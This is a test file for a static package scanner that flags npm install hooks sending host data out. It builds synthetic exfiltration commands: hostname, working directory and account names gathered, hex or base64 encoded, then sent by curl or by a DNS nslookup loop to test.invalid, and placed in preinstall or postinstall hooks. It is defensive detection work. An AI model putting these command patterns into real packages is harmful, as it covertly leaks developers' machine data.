import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { shellTransfer } from '../src/scanner/behavior/shell-flow.js';
import { parseCommands } from '../src/scanner/behavior/shell-syntax.js';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { Severity } from '../src/scanner/types.js';
import { makeTarball } from './helpers/package-tarball.js';

// Synthetic strings only. The analyzer has no shell, network or process adapter.
const group = 'record=$(hostname; pwd)';
const encode = 'echo "$record" | xxd -p';
const endpoint = 'https://test.invalid/audit';
const post = 'curl --data "$record" ' + endpoint;
const loop = 'while read -r part; do nslookup "$part.test.invalid" >/dev/null 2>&1; done';
const query = group + '; ' + encode + ' | ' + loop;
const serialized = JSON.stringify(query);
const start = 'const child = require("node:child_process");\n';
const archive = (source: string) => makeTarball([
  { path: 'package/entry.cjs', content: source },
  { path: 'package/package.json', content: JSON.stringify({ scripts: { preinstall: 'node entry.cjs' } }) },
]);
const inspect = (source: string) => analyzePackageTarball(archive(start + source));
const flow = (source: string) => inspect(source).findings.find(f => f.startupFlow);

describe('static command substitution and transfer provenance', () => {
  it('links only stdout on the same pipeline to the exact line read by the client', () => {
    for (const script of [query, query.replace('; echo', ' && echo'), query.replace('read -r', 'read'),
      query.replace('; do ', '\ndo\n').replace('; done', '\ndone\n'),
      query.replace('| while', '| head | while'),
      query.replace('$part.', '$' + '{part}.'), query.replace('hostname; pwd', 'uname -n; pwd; date')]) {
      assert.deepEqual(shellTransfer(script), {
        kinds: ['hostname', 'directory'], shell: { client: 'nslookup', encoding: 'hex', readLoop: true },
      }, script);
    }
  });

  it('follows an independent assignment, argument and stdin only for supported options', () => {
    for (const [script, encoding, count = 2] of [
      [group + '; ' + post, 'plain'],
      [group + '; ' + encode + ' | curl -fsS --data-binary @- ' + endpoint, 'hex'],
      [group + '; ' + encode.replace('xxd -p', 'hexdump -v -e \'1/1 "%02x"\'') + ' | curl -d @- ' + endpoint, 'hex'],
      [group + '; encoded=$(printf "%s" "$record" | base64); curl -d "$encoded" ' + endpoint, 'base64'],
      [group + '; encoded=$(' + encode + '); /usr/bin/curl --data "$encoded" "$(hostname).test.invalid"', 'hex'],
      ['record=$(cat /docs/*; whoami; pwd); curl --data "$record" "$(hostname)tag.test.invalid"', 'plain', 3],
      ['record=$(whoami; hostnamectl | grep os; pwd; ip link | awk \'1\'); ' + post, 'plain'],
      ['a=$(id -un); b=$(pwd); /bin/curl --data-raw "$a:$b" ' + endpoint, 'plain'],
    ] as const) {
      const found = shellTransfer(script);
      assert.deepEqual(found?.shell, { client: 'curl', encoding, readLoop: false }, script);
      assert.equal(found?.kinds.length, count);
    }
    assert.deepEqual(shellTransfer('v=$(hostname); v=$(whoami); curl -d "$v" ' + endpoint)?.kinds, ['account']);
    assert.equal(shellTransfer('record=$(hostnamectl | grep os); ' + post), undefined);
  });

  it('respects shell quoting, binding resets, unrelated data and control flow', () => {
    for (const script of [
      query.replace('record=$(', 'record=\'$(').replace('pwd)', 'pwd)\''),
      query.replace('"$record"', "'$record'"), query.replace('"$record"', '"\\$record"'),
      query.replace('echo', 'record=clean; echo'), query.replace('echo', 'echo ignored; echo'),
      query.replace('echo', 'false && echo'), query.replace('echo', 'exit; echo'),
      query.replace('read -r part', 'read other'), query.replace('part.test', 'part2.test'),
      query.replace('$part.', '$(hostname).'),
      query.replace('part.test', 'record.test'), query.replace('part.test.invalid', 'part.test.local'),
      query.replace('part.test.invalid', 'part.test.localhost'), query.replace('nslookup', 'echo nslookup'),
      query.replace('do ', 'do part=clean; '), query.replace('do ', 'do if flag; then '),
      query.replace('while', '"while"'), query.replace('xxd -p', 'xxd -p other.file'), query.replace('xxd -p', 'tee'),
      query.replace('xxd -p', 'xxd -p | head -n 0'), query.replace('xxd -p', 'echo clear'),
      query.replace('xxd -p', 'hexdump -v -e \'1/1 "%02x"\''), query.replace('do ', 'do; '),
      query.replace('hostname;', 'hostname >/dev/null;'), query.replace('echo', 'echo >/dev/null'),
      query.replace('nslookup', 'nslookup -help'), query.replace('part.test', 'part..test'),
      query.replace('part.test.invalid', 'part.test.invalid/ignored'), query.replace('part.test', 'part.$zone'),
      query.replace('; echo', ' || echo'), query.replace('pwd', 'pwd; exit'), query.replace('; done', ''),
      query.replace('2>&1', '2>&1 && false'), query + ' || other', query + '; unknown',
      'echo ' + JSON.stringify(query), 'test=false; if test; then ' + query + '; fi',
      group + '; ' + post.replace('--data', '--output'), group + '; ' + post.replace('--data', '--unknown'),
      group + '; ' + post.replace('$record', '@$record'), group + '; ' + post.replace('$record', '$other'),
      group + '; ' + post.replace('"$record"', '$record*'), group + '; ' + post.replace('test.invalid','*.invalid'),
      group + '; ' + post.replace('"$record"', '""$record'),
      group + '; ' + post.replace('curl', 'cu?l'), query.replace('xxd -p', 'xxd -p *'),
      group + '; ' + post + ' https://localhost', group + '; ' + post.replace('curl', '/opt/project/curl'),
      group + '; ' + encode + ' | curl -d static ' + endpoint, group + '; ' + post.replace('$record', 'literal'),
      group + '; curl -d "$record" "$domain.test.invalid"', group + '; curl -d "$record" "https://test.invalid@127.0.0.1/"',
      ...['localhost', 'local', '127.1', '10.1.1.1', '172.16.0.1', '192.168.1.5', 'dev.local', 'fixture.localhost']
        .map(name => group + '; ' + post.replace('test.invalid', name)),
    ]) assert.equal(shellTransfer(script), undefined, script);
  });

  it('rejects malformed, ambiguous and over-budget syntax without evaluating it', () => {
    for (const invalid of ['a=$(', 'a=$()', 'a=$((1))', 'a=ok &&', 'a=ok |', 'a=$(pwd))',
      'a=$(' + 'x'.repeat(2049) + ')', 'a=$(' + '$(pwd);'.repeat(55) + ')', 'a=$(echo $(echo $(pwd)))',
      'x=$(pwd || hostname)', 'test & command', 'a=ok\n&& test', 'a=$1', 'a=$' + '{bad:-value}',
      'a=\x60x\x60', 'a=ok; # note', 'a="quote', "a='quote", 'a=$(pwd < file)',
      'echo ' + 'x '.repeat(140), 'echo ' + '$v '.repeat(49), 'echo $' + '{' + 'v'.repeat(65) + '}',
      'x;'.repeat(49), 'x'.repeat(2049), 'echo \0']) {
      assert.equal(parseCommands(invalid), undefined, invalid);
    }
    assert.ok(parseCommands('x'.repeat(2048)));
    assert.equal(shellTransfer(' '.repeat(2048) + query), undefined);
  });

  it('keeps incomplete commands inert at every truncation and delimiter boundary', () => {
    for (const script of [query, group + '; ' + post]) {
      for (let i = 0; i < script.length; ++i) {
        const prefix = script.slice(0, i);
        for (const token of ['\0', '`', '\r']) {
          assert.equal(shellTransfer(prefix + token + script.slice(i)), undefined);
        }
        if (i < script.indexOf('test.invalid')) assert.equal(shellTransfer(prefix), undefined);
      }
    }
  });
});

describe('startup command binding in archive scans', () => {
  it('attributes a direct hook only to a unique root manifest and its real phase', () => {
    const path = 'package/package.json';
    const manifest = (hook: string, name = path) => ({
      path: name, content: JSON.stringify({ scripts: { [hook]: query } }, null, 2),
    });
    const scan = (...items: ReturnType<typeof manifest>[]) => analyzePackageTarball(makeTarball(items));
    const positive = scan(manifest('postinstall'));
    const event = positive.findings.find(f => f.startupFlow)?.startupFlow;
    assert.equal(event?.phase,'postinstall');
    assert.deepEqual(event?.startupPath,[path]);
    assert.deepEqual(event?.sink,{filePath:path,line:3,kind:'dns'});
    assert.equal(positive.summary.startupAnalysis?.entries,1);
    assert.equal(positive.summary.startupAnalysis?.parsedFiles,0);
    const install = manifest('install');
    for (const cases of [
      [install,install], [install,manifest('test','package/PACKAGE.JSON')],
      [manifest('build')], [manifest('test'),manifest('install','package/nested/package.json')],
      [install,manifest('test','second/package.json')],
      [{path,content:JSON.stringify({scripts:{install:'echo ok && ' + query}})}],
    ]) assert.equal(scan(...cases).findings.some(f => f.startupFlow),false);
  });

  it('bounds repeated command inspection across an archive', () => {
    const text = 'curl ' + 'x'.repeat(1900);
    const result = inspect('const cmd=' + JSON.stringify(text) + ';\n' + 'child.exec(cmd);\n'.repeat(18));
    assert.equal(result.summary.startupAnalysis?.reviews[0]?.reason,'analysis-limit');
    assert.equal(result.findings.some(f => f.startupFlow),false);
    const cheap = inspect(('child.exec("echo hello");\n').repeat(30));
    assert.deepEqual(cheap.summary.startupAnalysis?.reviews,[]);
  });

  it('keeps a sanitized location and the same finding in streamed and buffered scans', async () => {
    const tar = archive(start + 'const submit = child.exec; submit(' + serialized + ', () => {});');
    const result = analyzePackageTarball(tar);
    assert.deepEqual(await scanPackageTarball(tar), result);
    const finding = result.findings.find(f => f.startupFlow);
    assert.equal(finding?.ruleId, 'content-startup-data-flow');
    assert.equal(finding.severity, Severity.High);
    assert.equal(finding.startupFlow?.phase, 'preinstall');
    assert.deepEqual(finding.startupFlow?.sink, { kind: 'dns', filePath: 'package/entry.cjs', line: 2 });
    assert.equal(finding.startupFlow?.shell?.readLoop, true);
    assert.doesNotMatch(JSON.stringify(finding), /test\.invalid|record=|read -r|xxd|\$part/);
    assert.deepEqual(result.summary.startupAnalysis?.activities?.map(a => a.operation),
      ['process-launch', 'external-request', 'host-identity']);
  });

  it('requires shell interpretation by a real process binding on a reachable path', () => {
    for (const source of [
      'child.execSync(' + serialized + ')', 'child.exec(' + serialized + ', {shell:"/bin/sh"})',
      'child.exec(' + serialized + ', {...{timeout: 100}})',
      'child.spawn("/bin/sh", ["-c", ' + serialized + '])',
      'child.execFile("bash", ["-c", ' + serialized + '], () => {})',
    ]) assert.ok(flow(source)?.startupFlow?.shell, source);
    for (const source of [
      'child.execFile(' + serialized + ')', 'child.spawn("printf", [' + serialized + '])',
      'child.spawn("sh", ["script", ' + serialized + '])', 'child.exec(' + serialized + ', {shell:"cmd.exe"})',
      'child.exec(' + serialized + ', {shell:unknown})', 'child.exec = fake; child.exec(' + serialized + ')',
      'child.exec(' + serialized + ', {...unknown})', 'child.exec(' + serialized + ', {[option]:value})',
      'const opts={}; const alias=opts; alias[key]="cmd.exe"; child.exec(' + serialized + ',opts)',
      'child.spawn("sh", ["-c", ' + serialized + '], { ...options })',
      'function later(){ child.exec(' + serialized + ') }',
      'function test(child) {child.exec(' + serialized + ')} test({exec(){}})',
      'if (disabled) child.exec(' + serialized + ')', 'const unused=' + serialized,
      'const a=["-c",' + serialized + '];a[0]="ignored";child.spawn("sh",a)',
    ]) assert.equal(flow(source), undefined, source);
  });

  it('does not elevate a single identifier or cross process boundaries', () => {
    const one = inspect('child.exec(' + JSON.stringify(query.replace('; pwd', '')) + ')');
    assert.equal(one.findings.some(f => f.startupFlow), false);
    assert.equal(one.summary.startupAnalysis?.reviews[0]?.reason, 'single-identifier');
    assert.equal(flow('child.exec(' + JSON.stringify(group) + '); child.exec(' + JSON.stringify(post) + ')'), undefined);
  });
});
